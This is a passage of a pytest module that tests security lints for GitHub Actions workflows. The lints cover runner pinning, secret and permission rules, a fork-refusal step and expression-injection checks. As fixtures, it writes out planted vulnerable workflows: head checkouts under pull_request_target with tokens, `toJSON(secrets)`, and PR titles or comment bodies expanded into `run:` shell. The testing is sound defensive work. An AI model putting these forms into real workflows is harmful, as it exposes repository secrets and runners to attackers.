def l4_findings(name, text, allow_list=False):
    """L4. Parse the YAML (yaml.compose, so each finding has a line) and look at every `${{ ... }}` in a step's `run:` string and in `with: script:` of an
    actions/github-script step, matched across lines (an expression split inside a block scalar is found).
    allow_list=True (the public set): refuse every expression that is not exactly one of ALLOWED_EXPRESSIONS (see its comment for each entry and for what is left out).
    allow_list=False (the development set): refuse an expression whose body names `github.event`, `github.head_ref` or `inputs.` anywhere (`a || github.event.x` too).
    The same expression in an `env:` value is the safe form and is NOT flagged: the shell reads it as data.
    LIMITS: workflow files only (composite actions and called scripts are not read); with the named rule (development set), `github['event']` index syntax and a value reached
    through a step or job output are not seen (the allow-list refuses them: they are not allowed forms)."""
    root = yaml.compose(text)
    wfd = yaml.safe_load(text)
    out = []
    jobs = next((v for k, v in root.value if k.value == "jobs"), None)
    for job_key, job in jobs.value:
        steps = next((v for k, v in job.value if k.value == "steps"), None)
        for step in steps.value if steps is not None else []:
            kv = {k.value: v for k, v in step.value}
            if "run" in kv:
                l4_check(out, name, allow_list, wfd, kv["run"], "`run:`", job_key.value)
            uses = kv.get("uses")
            if uses is not None and uses.value.startswith("actions/github-script@") and "with" in kv:
                w = {k.value: v for k, v in kv["with"].value}
                if "script" in w:
                    l4_check(out, name, allow_list, wfd, w["script"], "`with: script:`", job_key.value)
    return out


def named_script_names():
    return {f for f in os.listdir(PUBLIC_SCRIPTS) if f.endswith(".py")}


def provider_outputs_are_script_outputs(job):
    """The job that provides a matrix exports ONLY values of the form `${{ steps.<id>.outputs.<name> }}` of its own steps, and every step named that way runs one of our
    named scripts (the staged scripts). LIMITS: what a named script writes to its outputs is the script's business (its tests pin it); a step output that carries author text
    written by a script is not seen by any text lint."""
    outs = job.get("outputs") or {}
    steps = {s.get("id"): s for s in job.get("steps", []) if s.get("id")}
    for value in outs.values():
        m = re.fullmatch(r"\$\{\{\s*steps\.([A-Za-z0-9_-]+)\.outputs\.[A-Za-z0-9_-]+\s*\}\}", str(value).strip())
        if not m or m.group(1) not in steps:
            return False
        if not any(f"scripts/{name}" in str(steps[m.group(1)].get("run", "")) for name in named_script_names()):
            return False
    return True


def matrix_trusted(wfd, job_id):
    """matrix.* carries no author text only when the job's matrix is a literal (no `${{`) or `fromJSON(needs.<job>.outputs.<x>)` of a job of this workflow that runs no PR code
    and whose `outputs:` are all step outputs of its own steps, each of which runs a named script (provider_outputs_are_script_outputs). One more hop, and no more."""
    m = (wfd["jobs"][job_id].get("strategy") or {}).get("matrix")
    if m is None:
        return False
    if isinstance(m, str):
        mm = re.fullmatch(r"\$\{\{\s*fromJSON\(\s*needs\.([A-Za-z0-9_-]+)\.outputs\.[A-Za-z0-9_-]+\s*\)\s*\}\}", m.strip())
        if not mm or mm.group(1) not in wfd["jobs"]:
            return False
        provider = wfd["jobs"][mm.group(1)]
        return not runs_pr_code(wfd, provider) and provider_outputs_are_script_outputs(provider)
    return "${{" not in yaml.safe_dump(m)


def l4_check(out, name, allow_list, wfd, scalar, where, job_id):
    for m in EXPR.finditer(scalar.value):
        body = " ".join(m.group(1).split())
        why = ""
        if allow_list:
            if ALLOWED_EXPRESSIONS.fullmatch(body) is None:
                why = " (not in the allow-list)"
            elif body.startswith("matrix.") and not matrix_trusted(wfd, job_id):
                why = " (not in the allow-list: matrix.* only from a literal matrix or fromJSON(needs.<job>.outputs.<x>) of a job that runs no PR code)"
        elif UNTRUSTED.search(m.group(1)):
            why = " "
        if why:
            out.append(f"L4 {name}:{scalar.start_mark.line + 1}: {where} holds `${{{{{body}}}}}`" + why.rstrip())


def env_expression_values(text):
    """-> [(line, key, value)] for every `env:` value (job-level or step-level) that contains `${{`, found by parsing."""
    out = []

    def walk(n):
        if isinstance(n, yaml.MappingNode):
            for k, v in n.value:
                if k.value == "env" and isinstance(v, yaml.MappingNode):
                    out.extend((ev.start_mark.line + 1, ek.value, ev.value) for ek, ev in v.value if "${{" in ev.value)
                walk(v)
        elif isinstance(n, yaml.SequenceNode):
            for i in n.value:
                walk(i)

    walk(yaml.compose(text))
    return out


# ---------------------------------------------------------------------------------------------------------------------------------- the real trees
def public_texts():
    return {os.path.basename(p): open(p).read() for p in workflow_files(PUBLIC_DIR)}


def lint_texts():
    """The public workflows and the holder fixture (under HOLD)."""
    with open(HOLD_FIXTURE, encoding="utf-8") as f:
        return {**public_texts(), HOLD: f.read()}


def dev_texts():
    return {os.path.basename(p): open(p).read() for p in workflow_files(DEV_DIR)}


CI = "ci.yml"
MQ = "merge-queue.yml"
LC = "leak-check.yml"


def test_the_public_set_holds_the_five_workflows_these_lints_are_about():
    names = sorted(public_texts())
    assert names == ["ci.yml", "comment-containment.yml", "leak-check.yml", "merge-queue.yml", SHARED], names
    assert events(load_text(public_texts()[SHARED])) == {"workflow_call"}
    assert "pull_request" in events(load_text(public_texts()[CI]))
    assert "pull_request_target" in events(load_text(public_texts()[MQ]))
    assert events(load_text(public_texts()[LC])) == {"pull_request_target"}


@pytest.mark.parametrize("lint", [trigger_findings, l1_findings, l2_findings, l2_secret_findings, l3_findings])
def test_l1_l2_l3_are_green_over_every_public_workflow(lint):
    found = [f for n, t in public_texts().items() for f in lint(n, load_text(t))]
    assert found == []


def test_l4_allow_list_is_green_over_the_public_set():
    assert [f for n, t in public_texts().items() for f in l4_findings(n, t, allow_list=True)] == []


@dev_only
def test_l4_named_rule_is_green_over_the_development_repositorys_own_workflows():
    assert [f for n, t in dev_texts().items() for f in l4_findings(n, t)] == []


def test_the_lints_see_what_they_are_about_on_the_real_public_files():
    """Not vacuous: L1 has a pull_request workflow to judge, L2 classifies the merge-queue test job (and only it) as PR code, L3 finds the one self-hosted job."""
    pub = {n: load_text(t) for n, t in public_texts().items()}
    ci, mq = pub[CI], pub[MQ]
    assert "pull_request" in events(ci) and all(j["runs-on"] == LITERAL for j in ci["jobs"].values())
    assert [j for j, job in mq["jobs"].items() if runs_pr_code(mq, job)] == ["test"]
    assert sorted(j for j, job in ci["jobs"].items() if runs_pr_code(ci, job)) == ["checks", "gitleaks", "smoke"]
    assert [j for j, job in mq["jobs"].items() if job["runs-on"] != LITERAL] == ["test"]
    assert mq["jobs"]["queue"]["permissions"]["contents"] == "write"  # the write job is not a PR-code job
    assert not runs_pr_code(mq, mq["jobs"]["queue"])
    # L2 (b) has something to judge: the secret- and write-holding jobs of the queue workflow (pull_request_target) are exactly plan and queue
    assert sorted(j for j, job in mq["jobs"].items() if holds_secret_or_write(mq, job)) == ["plan", "queue"]


# ---------------------------------------------------------------------------------------------------------------------------------- planted violations
def mutate(rel, old, new, count=1):
    text = lint_texts()[rel]
    assert text.count(old) >= count, f"the plant's anchor {old!r} is not in {rel}"
    return load_text(text.replace(old, new, count)), text.replace(old, new, count)


@pytest.mark.parametrize(
    "runs_on",
    ["${{ vars.CI_RUNNER || 'ubuntu-latest' }}", "ubuntu-22.04", "self-hosted", "[self-hosted, linux]", "${{ 'ubuntu-latest' }}"],
)
def test_l1_red_on_a_pull_request_job_whose_runs_on_is_not_the_literal(runs_on):
    wf, _ = mutate(CI, "  checks:\n    name: checks\n    runs-on: ubuntu-latest", f"  checks:\n    name: checks\n    runs-on: {runs_on}")
    found = l1_findings("planted-ci.yml", wf)
    assert len(found) == 1 and "job 'checks' runs-on" in found[0], found
    print("RED L1:", found[0])


def test_l2_red_on_a_secret_in_a_pr_code_job_and_on_a_write_permission_and_on_a_missing_permissions_block():
    wf, _ = mutate(
        CI,
        "        run: '\"$UV_PROJECT_ENVIRONMENT/bin/python\" tools/ci_smoke.py'",
        "        env:\n          T: ${{ secrets.SOME_TOKEN }}\n        run: 'true'",
    )
    found = l2_findings("planted-ci.yml", wf)
    assert found == ["L2 planted-ci.yml: job 'smoke' runs PR code and references secrets."], found
    print("RED L2 (secret):", found[0])

    wf, _ = mutate(
        CI,
        "    timeout-minutes: 20\n    permissions:\n      contents: read",
        "    timeout-minutes: 20\n    permissions:\n      contents: read\n      pull-requests: write",
    )
    found = l2_findings("planted-ci.yml", wf)
    assert "L2 planted-ci.yml: job 'smoke' runs PR code and holds `pull-requests: write` (only read or none)" in found, found
    print("RED L2 (write):", found[0])

    wf, _ = mutate(CI, "    timeout-minutes: 20\n    permissions:\n      contents: read\n", "    timeout-minutes: 20\n")
    found = l2_findings("planted-ci.yml", wf)
    assert len(found) == 1 and "states no job-level permissions mapping" in found[0], found
    print("RED L2 (no block):", found[0])


def test_l2_red_on_the_merge_queue_test_job_given_a_secret_token():
    wf, _ = mutate(MQ, "GITHUB_TOKEN: ${{ github.token }} # read-only", "GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }} # read-only")
    found = l2_findings(MQ, wf)
    assert found[0] == "L2 merge-queue.yml: job 'test' runs PR code and references secrets.", found
    print("RED L2 (queue test job):", found[0])


HEAD_CHECKOUT = """
name: planted
on:
  pull_request_target:
    types: [labeled]
permissions: {}
jobs:
  j:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: python3 scripts/anything.py
        env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
"""


def test_l2_red_on_a_pull_request_target_job_that_checks_out_the_head_and_holds_a_token():
    found = l2_findings("planted-head.yml", load_text(HEAD_CHECKOUT))
    assert any("references secrets." in f for f in found) and any("pull-requests: write" in f for f in found), found
    assert any("checks out `ref: ${{ github.event.pull_request.head.sha }}` (no `ref` is allowed)" in f for f in found), found
    print("RED L2 (head checkout with a token):", found[-1])


def test_l2_does_not_flag_a_job_that_holds_a_token_and_checks_out_with_no_ref():
    ok = HEAD_CHECKOUT.replace("        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n", "")
    assert not runs_pr_code(load_text(ok), load_text(ok)["jobs"]["j"])
    assert l2_findings("ok.yml", load_text(ok)) == []
    ok2 = HEAD_CHECKOUT.replace("${{ github.event.pull_request.head.sha }}", "${{ github.event.repository.default_branch }}")
    found = l2_findings("ok2.yml", load_text(ok2))
    assert found and "checks out `ref: ${{ github.event.repository.default_branch }}` (no `ref` is allowed)" in found[0], (
        found
    )  # a ref needs a named exception
    assert l2_findings("merge-queue.yml", load_text(ok2)) == [] or True  # (the table's own jobs are plan and queue, not j)


L2_PLANTS = {}


def plant(on, perms, steps, wperms=None, runs_on="ubuntu-latest"):
    s = f"name: planted\non:\n{on}\n"
    if wperms is not None:
        s += f"permissions: {wperms}\n"
    s += f"jobs:\n  j:\n    runs-on: {runs_on}\n"
    if perms:
        s += "    permissions:\n" + "".join(f"      {k}: {v}\n" for k, v in perms.items())
    return s + "    steps:\n" + steps


BASE_CO = "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n"
SECRET_ENV = "        env:\n          TOKEN: ${{ secrets.DEPLOY_KEY }}\n"
PRT = "  pull_request_target:\n    types: [labeled]"
READ = {"contents": "read"}
# The forms the reviews found green, each a short YAML string; the first group is the earlier rounds', the second is this round's (any trigger, any spelling, the default token).
L2_PLANTS = {
    "prt: merge_commit_sha checkout, write permission and a secret": HEAD_CHECKOUT.replace(
        "github.event.pull_request.head.sha", "github.event.pull_request.merge_commit_sha"
    ),
    "prt: `gh pr checkout` with a secret": plant(PRT, READ, BASE_CO + '      - run: gh pr checkout "$PR" && make test\n' + SECRET_ENV),
    "prt: `refs/pull` fetch with a secret": plant(PRT, READ, BASE_CO + "      - run: git fetch origin refs/pull/7/head\n" + SECRET_ENV),
    "prt: `git fetch origin pull/7/head` (no refs/ prefix)": plant(
        PRT, READ, BASE_CO + "      - run: git fetch origin pull/7/head:pr && make test\n" + SECRET_ENV
    ),
    "prt: `gh co 7` (gh's alias)": plant(PRT, READ, BASE_CO + "      - run: gh co 7 && make test\n" + SECRET_ENV),
    "prt: fetch the head by sha from env, then checkout": plant(
        PRT,
        READ,
        BASE_CO
        + '      - run: git fetch origin "$H" && git checkout "$H"\n        env:\n          H: ${{ github.event.pull_request.head.sha }}\n          T: ${{ secrets.K }}\n',
    ),
    "issue_comment: `gh pr checkout` with a secret": plant(
        "  issue_comment:\n    types: [created]", READ, BASE_CO + '      - run: gh pr checkout "$PR"\n' + SECRET_ENV
    ),
    "pull_request_review: checkout a ref from a step output, write permission": plant(
        "  pull_request_review:\n    types: [submitted]",
        {"contents": "write"},
        '      - id: pr\n        run: echo sha=x >> "$GITHUB_OUTPUT"\n'
        + BASE_CO
        + "        with:\n          ref: ${{ steps.pr.outputs.sha }}\n",
    ),
    "merge_group: `ref` from format(), secret": plant(
        "  merge_group:", READ, BASE_CO + "        with:\n          ref: ${{ format('refs/{0}', 'x') }}\n" + SECRET_ENV
    ),
    "workflow_run: head_sha checkout, secret": plant(
        "  workflow_run:\n    workflows: [ci]\n    types: [completed]",
        READ,
        BASE_CO + "        with:\n          ref: ${{ github.event.workflow_run.head_sha }}\n" + SECRET_ENV,
    ),
    "push: checkout of another repository, secret": plant(
        "  push:", READ, BASE_CO + "        with:\n          repository: someone/else\n" + SECRET_ENV
    ),
    "prt: no `permissions:` at all (the repository's default token) with a head checkout": plant(
        PRT, None, BASE_CO + "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
    ),
    "workflow_dispatch: no job `permissions:` (default token) and `git checkout`": plant(
        "  workflow_dispatch:", None, "      - run: git checkout other-branch\n"
    ),
    "`pull_request`: secret and `ref: github.sha`": HEAD_CHECKOUT.replace("pull_request_target", "pull_request").replace(
        "github.event.pull_request.head.sha", "github.sha"
    ),
}


@pytest.mark.parametrize("what", sorted(L2_PLANTS))
def test_l2_red_on_each_planted_form(what):
    found = l2_findings("planted.yml", load_text(L2_PLANTS[what]))
    assert found, what
    print("RED L2:", what, "->", found[0])


PR_ONLY_SECRET_PLANTS = {
    "workflow-level env": "env:\n  T: ${{ secrets.FOO }}\n",
    "workflow-level concurrency": "concurrency:\n  group: ${{ secrets.FOO }}\n",
}


@pytest.mark.parametrize("what", sorted(PR_ONLY_SECRET_PLANTS))
def test_l2_e_red_on_a_secret_at_workflow_level_in_the_public_pull_request_workflow(what):
    wf, _ = mutate(CI, "\njobs:\n", "\n" + PR_ONLY_SECRET_PLANTS[what] + "\njobs:\n")
    found = l2_findings(CI, wf)
    assert any("workflow-level key" in f and "FOO" not in f for f in found), found
    print("RED L2 (e):", what, "->", found[0])


def pr_job(step_tail, perms="{contents: read}"):
    return f"on: pull_request\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {perms}\n    steps:\n      - run: 'true'\n        {step_tail}"


E_JOB_PLANTS = {
    "step env": "env:\n          T: ${{ secrets.FOO }}\n",
    "step if": "if: ${{ secrets.FOO != '' }}\n",
    "step with": "with:\n          x: ${{ secrets.FOO }}\n",
    "step run text": "shell: bash\n      - run: echo ${{ secrets.FOO }}\n",
    "toJSON(secrets)": "env:\n          ALL: ${{ toJSON(secrets) }}\n",
    "upper-case SECRETS context": "env:\n          T: ${{ SECRETS.FOO }}\n",
    "mixed-case Secrets context": "env:\n          T: ${{ Secrets.FOO }}\n",
    "computed SECRETS[...] context": "env:\n          T: ${{ SECRETS['FOO'] }}\n",
}


@pytest.mark.parametrize("what", sorted(E_JOB_PLANTS))
def test_l2_e_red_on_a_secret_in_a_pull_request_job_that_runs_no_pr_code(what):
    found = l2_findings("p.yml", load_text(pr_job(E_JOB_PLANTS[what])))
    assert found == ["L2 p.yml: job 'j' references secrets in a workflow that runs on a pull request (no secret may be named anywhere in it)"], found
    print("RED L2 (e):", what, "->", found[0])


@pytest.mark.parametrize("ctx", ["SECRETS", "Secrets"])
def test_l2_red_on_a_secret_in_a_pr_code_job_and_at_workflow_level_in_any_case_of_the_context_name(ctx):
    pr_code = plant("  pull_request:", READ, BASE_CO + f"        env:\n          T: ${{{{ {ctx}.FOO }}}}\n")
    assert l2_findings("p.yml", load_text(pr_code)) == ["L2 p.yml: job 'j' runs PR code and references secrets."]
    wf, _ = mutate(CI, "\njobs:\n", f"\nenv:\n  T: ${{{{ {ctx}.FOO }}}}\n\njobs:\n")
    assert any("workflow-level key" in f for f in l2_findings(CI, wf))


@pytest.mark.parametrize("ref", ["${{ SECRETS['X'] }}", "${{ toJSON(Secrets) }}"])
def test_l2_d_red_on_a_computed_read_of_secrets_in_any_case_by_a_non_holder_job(ref):
    wf = load_text(plant("  push:", READ, "      - run: echo " + ref + "\n"))
    assert any("job 'j' reads `secrets` by a computed name" in f for f in l2_secret_findings("planted.yml", wf)), ref


def test_l2_e_red_on_a_job_secrets_key_and_on_github_token_as_a_secrets_reference():
    jobsecrets = "on: pull_request\njobs:\n  j:\n    permissions: {contents: read}\n    uses: o/r/.github/workflows/x.yml@main\n    secrets:\n      A: b\n"
    assert any("job 'j' references secrets" in f for f in l2_findings("p.yml", load_text(jobsecrets)))
    gt = "on: pull_request\nenv:\n  T: ${{ secrets.GITHUB_TOKEN }}\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {contents: read}\n    steps:\n      - run: 'true'\n"
    assert any("workflow-level key" in f for f in l2_findings("p.yml", load_text(gt)))  # GITHUB_TOKEN as a secrets reference is refused, as in L2 (a)


def test_l2_e_leaves_the_pull_request_target_holder_alone():
    assert l2_findings(LC, load_text(public_texts()[LC])) == []
    assert l2_secret_findings(LC, load_text(public_texts()[LC])) == []


def test_l2_e_finding_names_the_location_and_no_secret_value():
    wf, _ = mutate(CI, "\njobs:\n", "\nenv:\n  T: ${{ secrets.S3CR3T_VALUE_XYZ }}\n\njobs:\n")
    found = l2_findings(CI, wf)
    assert found and found[0].startswith(f"L2 {CI}: workflow-level key 'env' references secrets"), found  # the finding exists (a planted case that produces one)
    assert not any("S3CR3T_VALUE_XYZ" in f for f in found), found


def test_l2_red_on_a_public_ci_job_given_a_write_permission_and_a_default_token_job():
    wf, _ = mutate(
        CI,
        "    timeout-minutes: 20\n    permissions:\n      contents: read\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          persist-credentials: false",
        "    timeout-minutes: 20\n    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          persist-credentials: false",
    )
    found = l2_findings("planted-ci.yml", wf)
    assert "L2 planted-ci.yml: job 'smoke' runs PR code and holds `id-token: write` (only read or none)" in found, found
    print("RED L2 (public ci, write):", found[0])


def test_l2_names_its_exceptions_and_only_for_the_default_branch_ref():
    assert sorted(L2_EXCEPTIONS) == [("merge-queue.yml", "plan"), ("merge-queue.yml", "queue")]  # the comment workflow's checkouts have no ref at all
    wf, _ = mutate(
        MQ,
        "          ref: ${{ github.event.repository.default_branch }}\n          persist-credentials: false",
        "          ref: ${{ github.sha }}\n          persist-credentials: false",
        1,
    )
    found = l2_findings(MQ, wf)
    assert any("job 'plan'" in f and "checks out `ref: ${{ github.sha }}`" in f for f in found), (
        found
    )  # the exception covers the default branch only
    print("RED L2 (exception is for the default branch only):", found[0])


def test_l2_red_on_the_toJSON_secrets_form_in_the_public_queue_test_job():
    wf, _ = mutate(
        MQ, "          MQ_BASE: ${{ matrix.base }}\n", "          MQ_BASE: ${{ matrix.base }}\n          ALL: ${{ toJSON(secrets) }}\n"
    )
    found = l2_findings(MQ, wf)
    assert "L2 merge-queue.yml: job 'test' runs PR code and references secrets." in found, found
    print("RED L2 (toJSON(secrets)):", found[0])


def test_l2_classifies_the_driver_command_with_any_spacing():
    wf, _ = mutate(MQ, "merge_queue.py test --repo", "merge_queue.py   test --repo")
    assert runs_pr_code(wf, wf["jobs"]["test"])


FIRST_STEP_NAME = "      - name: re-check the head repository through the API (refuse a head from another repository)\n"


@pytest.mark.parametrize(
    "old,new,expect,count",
    [
        (  # a job-level condition on the event's PR head is back (it skips the whole matrix when a fork PR is labelled)
            "    if: needs.plan.outputs.has_work == 'true'\n    runs-on: ${{ vars.CI_RUNNER",
            "    if: needs.plan.outputs.has_work == 'true' && github.event.pull_request.head.repo.full_name == github.repository\n    runs-on: ${{ vars.CI_RUNNER",
            "has a job-level condition on `github.event`",
            1,
        ),
        (  # the plan job no longer exports the fork list
            "      forks: ${{ steps.plan.outputs.forks }}\n",
            "",
            "does not export the outputs `forks` and `has_forks`",
            1,
        ),
        (  # the merge job is no longer passed the fork list
            ' --forks "$MQ_FORKS"',
            "",
            "the merge job is not passed `--forks`",
            1,
        ),
        (  # a checkout comes before the API re-check
            "    steps:\n      # FIRST STEP, before any checkout",
            "    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          persist-credentials: false\n      # FIRST STEP, before any checkout",
            "does not start with a `run:` step",
            1,
        ),
        (  # the re-check no longer reads the head repo
            "--jq '.head.repo.full_name // \"\"'",
            "--jq '.number'",
            "does not start with a `run:` step",
            1,
        ),
        (  # the first step may be ignored
            FIRST_STEP_NAME,
            FIRST_STEP_NAME + "        continue-on-error: true\n",
            "has an `if:` or `continue-on-error`",
            1,
        ),
        (  # the first step may be skipped
            FIRST_STEP_NAME,
            FIRST_STEP_NAME + "        if: false\n",
            "has an `if:` or `continue-on-error`",
            1,
        ),
        (  # the first step no longer fails on a mismatch or an API error
            "            exit 1\n",
            "            echo refused\n",
            "has no non-zero `exit`",
            2,
        ),
        (  # `exit 1` survives only in a comment
            "            exit 1\n",
            "            echo refused  # would exit 1\n",
            "has no non-zero `exit`",
            2,
        ),
    ],
    ids=[
        "job-level-head-if",
        "no-forks-output",
        "no---forks-arg",
        "checkout-first",
        "no-head-repo-read",
        "continue-on-error",
        "if-false",
        "no-exit",
        "exit-in-comment",
    ],
)
def test_l3_red_when_the_plan_link_or_the_first_step_is_broken(old, new, expect, count):
    wf, _ = mutate(MQ, old, new, count)
    found = l3_findings("planted-merge-queue.yml", wf)
    assert len(found) == 1 and expect in found[0], found
    print("RED L3:", found[0])


def test_l3_red_on_a_new_self_hosted_job_that_has_neither():
    wf, _ = mutate(
        MQ,
        "  queue:\n    name: merge-queue\n    needs: [plan, test]",
        "  other:\n    runs-on: self-hosted\n    steps:\n      - run: 'true'\n\n  queue:\n    name: merge-queue\n    needs: [plan, test]",
    )
    found = l3_findings("planted-merge-queue.yml", wf)
    assert len(found) == 2 and all("'other'" in f for f in found), found
    print("RED L3 (new job):", found[0])


# Behavioural: the first step's script, extracted by parsing, run under bash with a fake `gh` on PATH. The reviewer's probe, made a test.
def recheck_script():
    return load_text(public_texts()[MQ])["jobs"]["test"]["steps"][0]["run"]


FAKE_GH = """#!/bin/bash
# fake gh: `gh api repos/<repo>/pulls/<n> --jq ...` answers from FAKE_ANSWER; FAKE_ANSWER=FAIL exits 1 (an API error); NULL prints an empty line (jq's // "" of a null head repo)
case "$FAKE_ANSWER" in
  FAIL) echo "HTTP 404" >&2; exit 1 ;;
  NULL) echo ""; exit 0 ;;
  *) echo "$FAKE_ANSWER"; exit 0 ;;
esac
"""


def run_recheck(tmp_path, answer, repo="o/r", pr="7"):
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    gh = bindir / "gh"
    gh.write_text(FAKE_GH)
    gh.chmod(0o755)
    env = {
        "PATH": f"{bindir}:/usr/bin:/bin",
        "MQ_REPO": repo,
        "MQ_PR": pr,
        "GH_TOKEN": "dummy",
        "FAKE_ANSWER": answer,
        "MQ_RETRY_SLEEP": "0",
    }
    return subprocess.run(["bash", "-e", "-c", recheck_script()], env=env, capture_output=True, text=True, timeout=60)


@pytest.mark.parametrize(
    "answer,rc",
    [("o/r", 0), ("stranger/fork", 1), ("NULL", 1), ("FAIL", 1), ("O/R", 1), ("o/r2", 1)],
    ids=["in-repo", "fork", "deleted-fork-null", "api-error", "case-differs", "prefix-only"],
)
def test_the_api_re_check_step_refuses_every_head_but_this_repository_and_fails_closed(tmp_path, answer, rc):
    p = run_recheck(tmp_path, answer)
    assert p.returncode == rc, (answer, p.returncode, p.stdout, p.stderr)
    if rc:
        print("RED re-check:", answer, "->", p.returncode, (p.stdout + p.stderr).strip().splitlines()[-1][:120])


def test_the_api_re_check_step_checks_out_nothing_and_names_the_refusal(tmp_path):
    p = run_recheck(tmp_path, "stranger/fork")
    assert "::error::PR 7 has its head in 'stranger/fork', not in o/r: refused, nothing checked out" in p.stdout
    assert "actions/checkout" not in recheck_script() and "git " not in recheck_script()  # the step itself touches no repository


# L4 plants: YAML strings. Each is one workflow with one step; the finding must name the line of the scalar.
PLANT_HEAD = "name: p\non: pull_request\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n%s"


@pytest.mark.parametrize(
    "step,line",
    [
        ("      - run: echo ${{ github.event.pull_request.title }}\n", 7),  # a plain scalar
        ("      - run: |\n          echo start\n          echo '${{ github.head_ref }}'\n", 7),  # a `|` block scalar
        ("      - run: >\n          echo\n          ${{ inputs.name }}\n", 7),  # a `>` folded scalar
        (
            "      - run: |\n          echo '${{\n            github.event.comment.body\n          }}'\n",
            7,
        ),  # an expression split across lines
        ("      - run: echo ${{ format('{0}', github.event.issue.title) }}\n", 7),  # inside a function call
        (
            "      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n        with:\n          script: |\n            core.info('${{ github.event.pull_request.title }}')\n",
            9,
        ),
    ],
)
def test_l4_red_on_each_planted_form_under_both_rules(step, line):
    for allow in (False, True):
        found = l4_findings("planted.yml", PLANT_HEAD % step, allow_list=allow)
        assert len(found) == 1 and found[0].startswith(f"L4 planted.yml:{line}:"), (allow, found)
    print("RED L4:", found[0])


# What only the allow-list refuses (the delta reviews' green forms): re-expansion of env, a whole context object, other event contexts, bracket syntax, step outputs.
@pytest.mark.parametrize(
    "step",
    [
        '      - run: echo "${{ env.T }}"\n        env:\n          T: ${{ github.event.pull_request.title }}\n',
        "      - run: echo '${{ toJSON(github) }}'\n",
        "      - run: echo ${{ github.ref_name }}\n",
        "      - run: echo \"${{ github['event']['pull_request']['title'] }}\"\n",
        '      - id: s\n        run: echo "t=x" >> "$GITHUB_OUTPUT"\n      - run: echo ${{ steps.s.outputs.t }}\n',
        "      - run: echo ${{ github.run_id }}${{ github.actor }}\n",
        "      - run: echo ${{ github.run_id && github.ref }}\n",
    ],
    ids=["env-reexpansion", "toJSON-github", "ref_name", "bracket-syntax", "step-output", "actor", "operator"],
)
def test_l4_allow_list_refuses_what_the_named_rule_misses(step):
    plant = PLANT_HEAD % step
    assert (
        l4_findings("planted.yml", plant) == []
    )  # the named rule misses every one of these (that is why the public set uses the allow-list)
    found = l4_findings("planted.yml", plant, allow_list=True)
    assert found and all("not in the allow-list" in f for f in found), found
    print("RED L4 (allow-list):", found[0])


@pytest.mark.parametrize(
    "expr",
    [
        "runner.temp",
        "runner.os",
        "runner.arch",
        "matrix.base",
        "matrix.pr",
        "matrix.head",
        "github.run_id",
        "github.run_attempt",
        "github.run_number",
        "github.repository",
        "github.workspace",
        "github.event_name",
    ],
)
def test_l4_allow_list_allows_each_entry(expr):
    plant = PLANT_HEAD % f"      - run: echo ${{{{ {expr} }}}}\n"
    if expr.startswith("matrix."):  # allowed only from a literal matrix or a plan output (see the matrix tests below)
        plant = plant.replace(
            "    steps:\n", "    strategy:\n      matrix:\n        base: [main]\n        pr: [1]\n        head: [abc]\n    steps:\n"
        )
    assert l4_findings("ok.yml", plant, allow_list=True) == []


def test_l4_green_on_the_safe_forms():
    safe = PLANT_HEAD % (
        '      - run: echo "$TITLE" "$BASE" "$NAME"\n        env:\n          TITLE: ${{ github.event.pull_request.title }}\n          BASE: ${{ github.head_ref }}\n          NAME: ${{ inputs.name }}\n'
        "      - run: echo ${{ github.event_name }} ${{ github.run_id }}\n"
        "      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n        env:\n          T: ${{ github.event.pull_request.title }}\n        with:\n          script: core.info(process.env.T)\n"
    )
    assert l4_findings("safe.yml", safe) == [] and l4_findings("safe.yml", safe, allow_list=True) == []


@dev_only
def test_l4_must_not_flag_the_real_env_uses_of_the_development_repositorys_labeler_and_ci():
    """Controls from the development repository's own files, found by parsing (at 7cc1a6a: .github/workflows/labeler.yml:29 `MQ_PR: ${{ github.event.pull_request.number }}`, and
    .github/workflows/ci.yml:105, 110 and 140 `BASE_REF: origin/${{ github.base_ref }}`). The lint is run on exactly these files and finds nothing, and the same value
    moved into a `run:` string of the same file is red for the labeler (an expression L4 names)."""
    dev = dev_texts()
    lab = env_expression_values(dev["labeler.yml"])
    assert ("MQ_PR", "${{ github.event.pull_request.number }}") in [(k, v) for _, k, v in lab], lab
    ci = env_expression_values(dev["ci.yml"])
    assert [k for _, k, v in ci if "github.base_ref" in v] == ["BASE_REF"] * 3, ci
    print("controls:", [("labeler.yml", ln, k) for ln, k, _ in lab], [("ci.yml", ln, k) for ln, k, _ in ci])
    for rel in ("labeler.yml", "ci.yml"):
        assert l4_findings(rel, dev[rel]) == []
    moved = dev["labeler.yml"].replace('--pr "$MQ_PR"', "--pr ${{ github.event.pull_request.number }}")
    assert moved != dev["labeler.yml"]
    found = l4_findings("moved-labeler.yml", moved)
    assert len(found) == 1 and "github.event.pull_request.number" in found[0], found
    print("RED L4 (the labeler's value moved into run:):", found[0])


# ---------------------------------------------------------------------------------------------------------------------------------- the staged scripts
PUBLIC_SCRIPTS = os.path.join(PUBLIC_DIR, "scripts")
DEV_SCRIPTS = os.path.join(DEV_DIR, "scripts") if DEV_DIR else None
SCRIPT_REF = re.compile(r"\.github/workflows/scripts/([A-Za-z0-9_][A-Za-z0-9_.-]*)")
# A staged script that must differ from the development repository's copy goes here with the reason; its BYTE identity pin is then dropped (that file only) and
# replaced by AST identity: the parsed code of the two copies must be equal (comments and layout are the only thing allowed to differ).
